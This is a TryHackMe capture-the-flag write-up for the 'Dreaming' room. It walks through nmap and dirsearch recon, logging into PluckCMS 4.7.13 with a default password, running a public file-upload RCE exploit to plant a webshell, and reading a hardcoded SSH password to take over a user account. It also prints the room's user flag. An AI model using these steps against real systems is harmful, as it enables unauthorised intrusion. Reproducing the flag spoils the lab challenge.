# <div align="center">[Dreaming - TryHackMe writeup](https://tryhackme.com/room/dreaming)</div>

<div align="center">A beginner friendly machine focused on web exploitation and privilege escalation.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Dreaming" width="500" /></p>

Today, I tackled the **Dreaming room** on TryHackMe, a beginner-friendly machine focused on web exploitation and privilege escalation. In this write-up, I'll walk you through my step-by-step approach, from initial recon to capturing the user flag.

## Initial Reconnaissance

My first step was running an aggressive **Nmap scan** to enumerate open ports and services.

```
nmap -sC -sV -A 10.201.120.59
```

**Results:**

- `22/tcp` - SSH (OpenSSH 8.2p1)
- `80/tcp` - HTTP (Apache2 Ubuntu Default Page)

A web service and SSH were open, so I visited `http://10.201.120.59`, which showed the default Apache page.

<p align="center"><img src="images/02-apache-default.png" alt="Apache default page" /></p>

To dig deeper, I ran a directory enumeration using **dirsearch**:

```
dirsearch -u http://10.201.120.59
```

**Discovery:**

- I found an interesting directory: `/app/`

<p align="center"><img src="images/03-app-dir.png" alt="The /app directory" /></p>

Inside `/app/`, I identified **PluckCMS version 4.7.13** running. This version is known to have vulnerabilities due to being outdated.

<p align="center"><img src="images/04-pluckcms-version.png" alt="PluckCMS 4.7.13" /></p>

Clicking into it led me to a PluckCMS interface. I attempted Local File Inclusion (LFI), but it didn't work as expected:

<p align="center"><img src="images/05-lfi-attempt.png" alt="LFI attempt" /></p>

However, there was an **admin login page** button.

<p align="center"><img src="images/06-admin-login.png" alt="Admin login page" /></p>

Trying common passwords and defaults, I successfully logged in with the password: `password`.

<p align="center"><img src="images/07-login-success.png" alt="Logged in" /></p>

<p align="center"><img src="images/08-admin-dashboard.png" alt="Admin dashboard" /></p>

## Exploiting PluckCMS

After logging in, I searched for vulnerabilities in **PluckCMS v4.7.13** and came across a known **File Upload RCE (CVE-2020-29607)**.

```
searchsploit pluck 4.7.13

Pluck CMS 4.7.13 - File Upload Remote Code Execution | php/webapps/49909.py
```

I downloaded the exploit locally:

```
searchsploit -m php/webapps/49909.py
```

Then, I ran the exploit script:

```
python3 exploit.py 10.201.120.59 80 "password" /app/pluck-4.7.13
```

The script output confirmed success:

```
Authentication was successful, uploading webshell
Uploaded Webshell to: http://10.201.120.59:80/app/pluck-4.7.13/files/shell.phar
```

Visiting the URL provided me with a **Pwny Shell**:

<p align="center"><img src="images/09-pwny-shell.png" alt="Pwny shell" /></p>

Checking `/etc/passwd`, I confirmed we were running as `www-data`.

<p align="center"><img src="images/10-etc-passwd.png" alt="Running as www-data" /></p>

## Privilege Escalation & Flag Capture

Although I could browse user home directories, I lacked read permissions. Exploring `/opt`, I found two interesting files:

- `getDreams.py`
- `test.py`

```
p0wny@shell:/opt# ls
getDreams.py
test.py
```

From `test.py`, I discovered **Lucien's password**:

```
p0wny@shell:/opt# cat test.py
import requests

#Todo add myself as a user
url = "http://127.0.0.1/app/pluck-4.7.13/login.php"
password = "HeyLucien#@1999!"
```

**Gaining Access:**

```
ssh lucien@10.201.120.59
# Password: HeyLucien#@1999!
```

Once logged in as **Lucien**, I captured the user flag:

```
cat lucien_flag.txt

THM{TH3_L1BR4R14N}
```

Thank you
